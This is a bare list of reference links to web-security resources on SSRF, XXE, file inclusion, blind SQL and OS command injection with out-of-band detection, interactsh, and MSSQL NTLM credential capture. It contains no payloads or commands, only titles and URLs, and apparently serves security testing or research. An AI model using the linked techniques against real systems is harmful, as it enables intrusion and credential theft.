- PayloadsAllTheThings — SSRF: https://swisskyrepo.github.io/PayloadsAllTheThings/Server%20Side%20Request%20Forgery/
- PayloadsAllTheThings — XXE Injection: https://swisskyrepo.github.io/PayloadsAllTheThings/XXE%20Injection/
- PayloadsAllTheThings — File Inclusion (RFI/LFI): https://swisskyrepo.github.io/PayloadsAllTheThings/File%20Inclusion/
- PortSwigger — Blind SQLi with time delays / OAST: https://portswigger.net/web-security/sql-injection/blind
- PortSwigger — Blind OS command injection (time delays + OOB): https://portswigger.net/web-security/os-command-injection
- PortSwigger — SSRF: https://portswigger.net/web-security/ssrf
- PortSwigger — Blind XXE / OOB: https://portswigger.net/web-security/xxe/blind
- PortSwigger — Burp Collaborator: https://portswigger.net/burp/documentation/collaborator
- sqlmap — injection detection (timing measurement): https://deepwiki.com/sqlmapproject/sqlmap/3.2-injection-detection
- sqlmap — Techniques (technique codes B/E/U/S/T/Q): https://github.com/sqlmapproject/sqlmap/wiki/Techniques
- ProjectDiscovery interactsh — overview/protocol/polling/correlation:
  https://docs.projectdiscovery.io/tools/interactsh/overview , https://github.com/projectdiscovery/interactsh
- NetSPI — MSSQL xp_dirtree UNC / NTLM: https://www.netspi.com/blog/technical-blog/network-penetration-testing/hijacking-sql-server-credentials-agent-jobs/
- HackTricks — SQL injection (Oracle OOB, dbms_pipe delay): https://book.hacktricks.wiki/en/pentesting-web/sql-injection/index.html
- Detectify — SSRF param names: https://blog.detectify.com/best-practices/server-side-request-forgery-ssrf/
- Tevora — cross-platform blind cmdi (nslookup): https://www.tevora.com/threat-blog/one-payload-to-rule-them-all-cross-platform-blind-os-command-injection/
- OWASP WSTG — Remote/Local File Inclusion testing: https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/11.1-Testing_for_Local_File_Inclusion
- Invicti — Remote File Inclusion: https://www.invicti.com/learn/remote-file-inclusion-rfi/
